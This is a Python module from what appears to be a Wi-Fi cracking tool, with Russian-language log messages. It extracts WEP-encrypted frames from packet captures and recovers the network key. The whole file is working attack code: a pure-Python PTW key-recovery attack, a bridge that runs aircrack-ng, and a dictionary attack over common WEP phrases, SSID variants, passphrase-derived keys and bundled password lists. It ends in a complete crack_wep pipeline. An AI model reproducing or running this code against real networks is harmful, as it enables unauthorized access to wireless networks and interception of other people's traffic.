"""Pure-Python WEP key recovery, packet extraction, and optional aircrack-ng bridge.

Supports:
- Extracting WEP-encrypted 802.11 DATA frames (Protected=1, ExtIV=0) from .pcap/.pcapng.
- Saving captured ``WepPacket`` frames to a standard ``DLT_IEEE802_11`` .pcap file.
- Fast RC4 + LLC/SNAP + full CRC-32 key verification for WEP-40 (5 B) and WEP-104 (13 B).
- Standard WEP-64 passphrase PRNG (4 x 5 B keys) and WEP-128 MD5 derivation (13 B key).
- Built-in PTW vote attack (for captures with >= 1000 unique IVs) and optional aircrack-ng.
- Dictionary + common/SSID-based attack (works with as few as 2-3 captured packets).
"""
from __future__ import annotations

import hashlib
import shutil
import struct
import subprocess
import time
import zlib
from collections import Counter
from dataclasses import dataclass
from pathlib import Path
from typing import Callable

from . import hc22000
from .models import CrackResult, Network

_LLC_SNAP = b"\xaa\xaa\x03\x00\x00\x00"
_COMMON_WEP_PHRASES = (
    "00000", "12345", "11111", "54321", "99999", "abcde", "admin", "guest", "money",
    "0000000000", "1234567890", "0123456789", "1111111111", "abcdef1234",
    "0000000000000", "1234567890123", "12345678", "password", "internet", "wireless",
    "12345678901234567890123456", "0123456789abcdef0123456789", "00000000000000000000000000",
)


@dataclass(frozen=True)
class WepPacket:
    bssid: str
    iv: bytes
    key_id: int
    ciphertext: bytes


def _norm_bssid(text: str) -> str:
    return (text or "").replace(":", "").replace("-", "").lower()


def rc4(key: bytes, data: bytes) -> bytes:
    """Standard RC4 keystream XOR (used by WEP with ``iv + secret_key``)."""
    key_len = len(key)
    s = list(range(256))
    j = 0
    for i in range(256):
        j = (j + s[i] + key[i % key_len]) & 0xFF
        s[i], s[j] = s[j], s[i]
    out = bytearray(len(data))
    i = 0
    j = 0
    for idx, byte in enumerate(data):
        i = (i + 1) & 0xFF
        j = (j + s[i]) & 0xFF
        s[i], s[j] = s[j], s[i]
        out[idx] = byte ^ s[(s[i] + s[j]) & 0xFF]
    return bytes(out)


def _rc4_prefix_matches(key: bytes, ciphertext: bytes, expected: bytes) -> bool:
    key_len = len(key)
    s = list(range(256))
    j = 0
    for i in range(256):
        j = (j + s[i] + key[i % key_len]) & 0xFF
        s[i], s[j] = s[j], s[i]
    i = 0
    j = 0
    for idx, exp in enumerate(expected):
        i = (i + 1) & 0xFF
        j = (j + s[i]) & 0xFF
        s[i], s[j] = s[j], s[i]
        if (ciphertext[idx] ^ s[(s[i] + s[j]) & 0xFF]) != exp:
            return False
    return True


def verify_wep_key(key: bytes, packets: list[WepPacket]) -> bool:
    """Verify a 5-byte (WEP-40) or 13-byte (WEP-104) key against captured packets."""
    if len(key) not in (5, 13) or not packets:
        return False
    valid = [p for p in packets if len(p.iv) == 3 and len(p.ciphertext) >= 12]
    if not valid:
        return False
    # Fast reject on LLC/SNAP header of the first packet.
    first = valid[0]
    if not _rc4_prefix_matches(first.iv + key, first.ciphertext, _LLC_SNAP):
        return False
    # Full CRC-32 check on up to 3 packets to eliminate 2^-48 false positives.
    checked = 0
    for pkt in valid[:3]:
        plain = rc4(pkt.iv + key, pkt.ciphertext)
        if plain[:6] != _LLC_SNAP:
            return False
        body, icv_bytes = plain[:-4], plain[-4:]
        calc = zlib.crc32(body) & 0xFFFFFFFF
        stored = struct.unpack("<I", icv_bytes)[0]
        if calc != stored:
            return False
        checked += 1
    return checked > 0


def derive_wep64_keys(passphrase: str) -> list[bytes]:
    """Derive the 4 standard 5-byte WEP-64 keys via the Neesus/Linksys LCG PRNG."""
    data = passphrase.encode("latin1", "ignore")
    if not data:
        return []
    val = [0, 0, 0, 0]
    for idx, byte in enumerate(data):
        val[idx & 3] ^= byte
    seed = val[0] | (val[1] << 8) | (val[2] << 16) | (val[3] << 24)
    keys: list[bytes] = []
    for _ in range(4):
        out = bytearray(5)
        for j in range(5):
            seed = (seed * 0x343FD + 0x269EC3) & 0xFFFFFFFF
            out[j] = (seed >> 16) & 0xFF
        keys.append(bytes(out))
    return keys


def derive_wep128_key(passphrase: str) -> bytes:
    """Derive the standard 13-byte WEP-128 key from MD5 of the 64-byte repeat."""
    data = passphrase.encode("latin1", "ignore")
    if not data:
        return b""
    repeated = (data * (64 // len(data) + 1))[:64]
    return hashlib.md5(repeated).digest()[:13]


def format_wep_key(key: bytes, *, source_phrase: str = "") -> str:
    hex_fmt = ":".join(f"{b:02X}" for b in key)
    if source_phrase:
        return f"{hex_fmt} ({source_phrase})"
    if all(32 <= b < 127 for b in key):
        return f"{hex_fmt} (ASCII: {key.decode('ascii')})"
    return hex_fmt


def extract_wep_packets(capture_path: Path, *, bssid: str = "") -> list[WepPacket]:
    """Extract WEP-encrypted DATA frames (Protected=1, ExtIV=0) from a capture."""
    target = _norm_bssid(bssid)
    packets: list[WepPacket] = []
    try:
        frames = list(hc22000.iter_frames(capture_path))
    except (hc22000.CaptureFormatError, OSError):
        return []

    for _linktype, raw in frames:
        frame = hc22000.strip_radiotap(raw)
        if len(frame) < 24 + 4 + 12:
            continue
        fc = frame[0] | (frame[1] << 8)
        if ((fc >> 2) & 0x03) != 2:  # DATA only
            continue
        if (fc & 0x4000) == 0:  # Protected bit
            continue
        to_ds = bool(fc & 0x0100)
        from_ds = bool(fc & 0x0200)
        if to_ds and not from_ds:
            ap = frame[4:10]
        elif from_ds and not to_ds:
            ap = frame[10:16]
        elif not to_ds and not from_ds:
            ap = frame[16:22]
        else:
            continue
        ap_hex = ap.hex()
        if target and ap_hex != target:
            continue
        hdr_len = 24
        if fc & 0x0080:
            hdr_len += 2
        if fc & 0x8000:
            hdr_len += 4
        if len(frame) < hdr_len + 4 + 12:
            continue
        body = frame[hdr_len:]
        if body[3] & 0x20:  # ExtIV=1 -> WPA/TKIP/CCMP, not WEP
            continue
        cipher = body[4:]
        if len(cipher) < 12:
            continue
        packets.append(WepPacket(
            bssid=ap_hex,
            iv=bytes(body[:3]),
            key_id=(body[3] >> 6) & 0x03,
            ciphertext=bytes(cipher),
        ))
    return packets


def write_wep_pcap(path: Path, packets: list[WepPacket]) -> Path:
    """Write ``WepPacket`` records as a valid ``DLT_IEEE802_11`` (105) .pcap file."""
    path.parent.mkdir(parents=True, exist_ok=True)
    # Global header: little-endian magic, v2.4, tz=0, sigfigs=0, snaplen=65535, DLT=105
    header = struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 105)
    now = int(time.time())
    chunks = [header]
    for idx, pkt in enumerate(packets):
        mac_hex = _norm_bssid(pkt.bssid)
        ap = bytes.fromhex(mac_hex) if len(mac_hex) == 12 else b"\x00" * 6
        dst = b"\xff\xff\xff\xff\xff\xff"
        # Minimal 802.11 DATA header: FC=0x4208 (DATA, FromDS=1, Protected=1), dur=0, addr1..3, seq=0
        dot11 = struct.pack("<HH", 0x4208, 0) + dst + ap + ap + struct.pack("<H", (idx & 0x0FFF) << 4)
        wep_hdr = pkt.iv[:3].ljust(3, b"\x00") + bytes([(pkt.key_id & 0x03) << 6])
        frame = dot11 + wep_hdr + pkt.ciphertext
        chunks.append(struct.pack("<IIII", now, idx % 1_000_000, len(frame), len(frame)))
        chunks.append(frame)
    path.write_bytes(b"".join(chunks))
    return path


def _ptw_votes_for(packets: list[WepPacket], key_len: int) -> list[Counter[int]]:
    """Compute PTW key-sum (sigma_i) votes using the known 6-byte LLC/SNAP header."""
    usable = min(key_len, len(_LLC_SNAP))
    votes: list[Counter[int]] = [Counter() for _ in range(usable)]
    for pkt in packets:
        if len(pkt.iv) != 3 or len(pkt.ciphertext) < usable + 4:
            continue
        iv = pkt.iv
        # Partial KSA for the first 3 rounds (IV bytes).
        s = list(range(256))
        j = 0
        for i in range(3):
            j = (j + s[i] + iv[i]) & 0xFF
            s[i], s[j] = s[j], s[i]
        s_inv = [0] * 256
        for idx, val in enumerate(s):
            s_inv[val] = idx
        j0 = j
        for k in range(usable):
            # Keystream byte k = ciphertext[k] ^ _LLC_SNAP[k]
            ks_k = pkt.ciphertext[k] ^ _LLC_SNAP[k]
            r = k + 1
            # Classic PTW relation: sigma_k = S_inv[(r - ks_k) mod 256] - (j0 + sum_{t=3}^{3+k} S[t])
            target_idx = s_inv[(r - ks_k) & 0xFF]
            s_sum = 0
            for t in range(3, 3 + k + 1):
                s_sum = (s_sum + s[t]) & 0xFF
            sigma = (target_idx - j0 - s_sum) & 0xFF
            votes[k][sigma] += 1
    return votes


def ptw_attack(packets: list[WepPacket], *, key_len: int = 5, max_trials: int = 4096) -> bytes | None:
    """Pure-Python PTW vote attack over known LLC/SNAP plaintext bytes.

    Works best on WEP-40 (5 bytes) with thousands of unique IVs; for WEP-104
    (13 bytes) only the first 6 bytes of LLC/SNAP are deterministic here, so
    ``aircrack-ng`` is strongly preferred when installed.
    """
    if key_len not in (5, 13) or not packets:
        return None
    usable = min(key_len, len(_LLC_SNAP))
    if usable < key_len:
        return None
    votes = _ptw_votes_for(packets, key_len)
    if any(not v for v in votes):
        return None
    # Rank top sigma_k candidates per byte position and test combinations.
    top_lists = [[val for val, _ in v.most_common(4)] for v in votes]
    trials = 0

    def dfs(pos: int, sigmas: list[int]) -> bytes | None:
        nonlocal trials
        if trials >= max_trials:
            return None
        if pos == key_len:
            trials += 1
            key = bytearray(key_len)
            prev = 0
            for i, sig in enumerate(sigmas):
                key[i] = (sig - prev) & 0xFF
                prev = sig
            cand = bytes(key)
            return cand if verify_wep_key(cand, packets) else None
        for val in top_lists[pos]:
            found = dfs(pos + 1, sigmas + [val])
            if found is not None:
                return found
        return None

    return dfs(0, [])


def find_aircrack() -> Path | None:
    """Return ``aircrack-ng`` executable path if installed locally or in PATH."""
    from . import app_dir

    root = app_dir()
    for candidate in (
        root / "assets" / "aircrack-ng.exe",
        root / "assets" / "aircrack-ng" / "bin" / "aircrack-ng.exe",
    ):
        if candidate.is_file():
            return candidate
    found = shutil.which("aircrack-ng")
    return Path(found) if found else None


def _run_aircrack(pcap_path: Path, bssid: str = "", *, timeout: float = 120.0) -> bytes | None:
    exe = find_aircrack()
    if exe is None or not pcap_path.is_file():
        return None
    cmd = [str(exe), "-q"]
    if bssid:
        cmd.extend(["-b", bssid])
    cmd.append(str(pcap_path))
    try:
        proc = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout, errors="replace")
    except (OSError, subprocess.TimeoutExpired):
        return None
    text = (proc.stdout or "") + "\n" + (proc.stderr or "")
    for line in text.splitlines():
        if "KEY FOUND!" in line and "[" in line and "]" in line:
            inner = line.split("[", 1)[1].split("]", 1)[0].strip()
            hex_clean = inner.replace(":", "").replace(" ", "")
            try:
                raw = bytes.fromhex(hex_clean)
                if len(raw) in (5, 13):
                    return raw
            except ValueError:
                continue
    return None


def _candidates_for_word(word: str) -> list[tuple[bytes, str]]:
    out: list[tuple[bytes, str]] = []
    if not word:
        return out
    raw = word.encode("latin1", "ignore")
    # Direct ASCII key (5 or 13 bytes)
    if len(raw) in (5, 13):
        out.append((raw, f"ASCII: {word}"))
    # Direct hex key (10 or 26 hex digits)
    clean = word.replace(":", "").replace("-", "").replace(" ", "")
    if len(clean) in (10, 26):
        try:
            out.append((bytes.fromhex(clean), f"HEX: {clean.upper()}"))
        except ValueError:
            pass
    # Standard WEP-64 PRNG (4 keys) & WEP-128 MD5
    for idx, k in enumerate(derive_wep64_keys(word), 1):
        out.append((k, f"{word} (WEP-64 #{idx})"))
    k128 = derive_wep128_key(word)
    if k128:
        out.append((k128, f"{word} (WEP-128)"))
    return out


def _ssid_candidates(ssid: str) -> list[str]:
    base = (ssid or "").strip()
    if not base:
        return []
    items = [base, base.lower(), base.upper()]
    digits = "".join(ch for ch in base if ch.isdigit())
    if digits:
        items.extend([digits, digits.zfill(5)[:5], digits.zfill(10)[:10]])
    return list(dict.fromkeys(i for i in items if i))


def dictionary_attack(
    packets: list[WepPacket],
    *,
    ssid: str = "",
    wordlists: tuple[Path, ...] = (),
    runtime: float = 180.0,
    on_log: Callable[[str], None] | None = None,
    on_progress: Callable[[float], None] | None = None,
    cancel_check: Callable[[], bool] | None = None,
) -> tuple[bytes, str] | None:
    """Try common WEP keys, SSID variants, and wordlists (ASCII, hex, PRNG, MD5)."""
    if not packets:
        return None
    log = on_log or (lambda _m: None)
    deadline = time.monotonic() + max(1.0, float(runtime))
    seen: set[bytes] = set()
    checked = 0

    def try_word(word: str) -> tuple[bytes, str] | None:
        nonlocal checked
        for key, label in _candidates_for_word(word):
            if key in seen:
                continue
            seen.add(key)
            checked += 1
            if verify_wep_key(key, packets):
                return key, label
        return None

    for phrase in (*_COMMON_WEP_PHRASES, *_ssid_candidates(ssid)):
        if cancel_check and cancel_check():
            return None
        hit = try_word(phrase)
        if hit is not None:
            return hit

    for wl in wordlists:
        if not wl or not Path(wl).is_file():
            continue
        log(f"WEP словарь: {Path(wl).name}…")
        try:
            with Path(wl).open("r", encoding="utf-8", errors="ignore") as fh:
                for raw in fh:
                    if cancel_check and cancel_check():
                        return None
                    if checked % 500 == 0:
                        if time.monotonic() >= deadline:
                            log("WEP: лимит времени словаря исчерпан.")
                            return None
                        if on_progress is not None:
                            elapsed_frac = 1.0 - max(0.0, deadline - time.monotonic()) / max(1.0, runtime)
                            on_progress(min(99.0, elapsed_frac * 100.0))
                    word = raw.strip()
                    if not word:
                        continue
                    hit = try_word(word)
                    if hit is not None:
                        return hit
        except OSError:
            continue
    return None


def crack_wep(
    packets: list[WepPacket],
    *,
    ssid: str = "",
    bssid: str = "",
    pcap_path: Path | None = None,
    wordlists: tuple[Path, ...] = (),
    runtime: float = 180.0,
    on_log: Callable[[str], None] | None = None,
    on_progress: Callable[[float], None] | None = None,
    cancel_check: Callable[[], bool] | None = None,
) -> CrackResult:
    """Run a full WEP recovery pipeline: aircrack-ng -> PTW -> dictionary."""
    log = on_log or (lambda _m: None)
    started = time.monotonic()
    net = Network(ssid=ssid, bssid=bssid, auth="WEP", protection="WEP")
    unique_ivs = len({p.iv for p in packets})
    if not packets:
        return CrackResult(
            network=net,
            success=False,
            method="wep",
            elapsed=time.monotonic() - started,
            error="В захвате не найдено WEP-пакетов (нужны кадры Protected=1, ExtIV=0).",
            remedy="Повторите захват во время активного трафика в сети или выберите другой .pcap/.pcapng.",
        )

    log(f"WEP: получено {len(packets)} пакетов ({unique_ivs} уникальных IV).")

    # 1. Optional aircrack-ng for large captures (>= 4000 unique IVs).
    if pcap_path is not None and unique_ivs >= 4000 and find_aircrack() is not None:
        log("WEP: пробую aircrack-ng (PTW)…")
        hit = _run_aircrack(pcap_path, bssid=bssid, timeout=min(120.0, max(15.0, runtime)))
        if hit is not None and verify_wep_key(hit, packets):
            return CrackResult(
                network=net,
                password=format_wep_key(hit),
                success=True,
                method="WEP (aircrack-ng)",
                elapsed=time.monotonic() - started,
                summary=f"Ключ найден по {unique_ivs} IV через aircrack-ng.",
                verified=True,
            )

    # 2. Built-in PTW vote attack (>= 1000 unique IVs).
    if unique_ivs >= 1000 and not (cancel_check and cancel_check()):
        log("WEP: запускаю встроенный криптоанализ PTW (WEP-40)…")
        if on_progress is not None:
            on_progress(10.0)
        hit = ptw_attack(packets, key_len=5)
        if hit is not None:
            return CrackResult(
                network=net,
                password=format_wep_key(hit),
                success=True,
                method="WEP (PTW)",
                elapsed=time.monotonic() - started,
                summary=f"Ключ восстановлен криптоанализом PTW по {unique_ivs} уникальным IV.",
                verified=True,
            )

    # 3. Dictionary + standard WEP-64 PRNG / WEP-128 MD5 generators.
    if not wordlists:
        from . import app_dir

        assets = app_dir() / "assets"
        wordlists = tuple(
            p for p in (assets / "probable-wpa.txt", assets / "rockyou-wpa.txt") if p.is_file()
        )
    hit = dictionary_attack(
        packets,
        ssid=ssid,
        wordlists=wordlists,
        runtime=runtime,
        on_log=log,
        on_progress=on_progress,
        cancel_check=cancel_check,
    )
    if hit is not None:
        key, source = hit
        return CrackResult(
            network=net,
            password=format_wep_key(key, source_phrase=source),
            success=True,
            method="WEP (словарь)",
            elapsed=time.monotonic() - started,
            summary=f"Ключ подтверждён по RC4 + CRC-32 ({len(packets)} пакетов, {unique_ivs} IV).",
            verified=True,
        )

    stopped = bool(cancel_check and cancel_check())
    return CrackResult(
        network=net,
        success=False,
        method="wep",
        elapsed=time.monotonic() - started,
        error=("Подбор WEP остановлен." if stopped else
               f"WEP-ключ не найден ({unique_ivs} уникальных IV)."),
        remedy=("Для гарантированного PTW-взлома нужно больше уникальных IV (обычно 5 000–40 000) "
                "при активном трафике или aircrack-ng." if not stopped else ""),
        verified=False,
    )
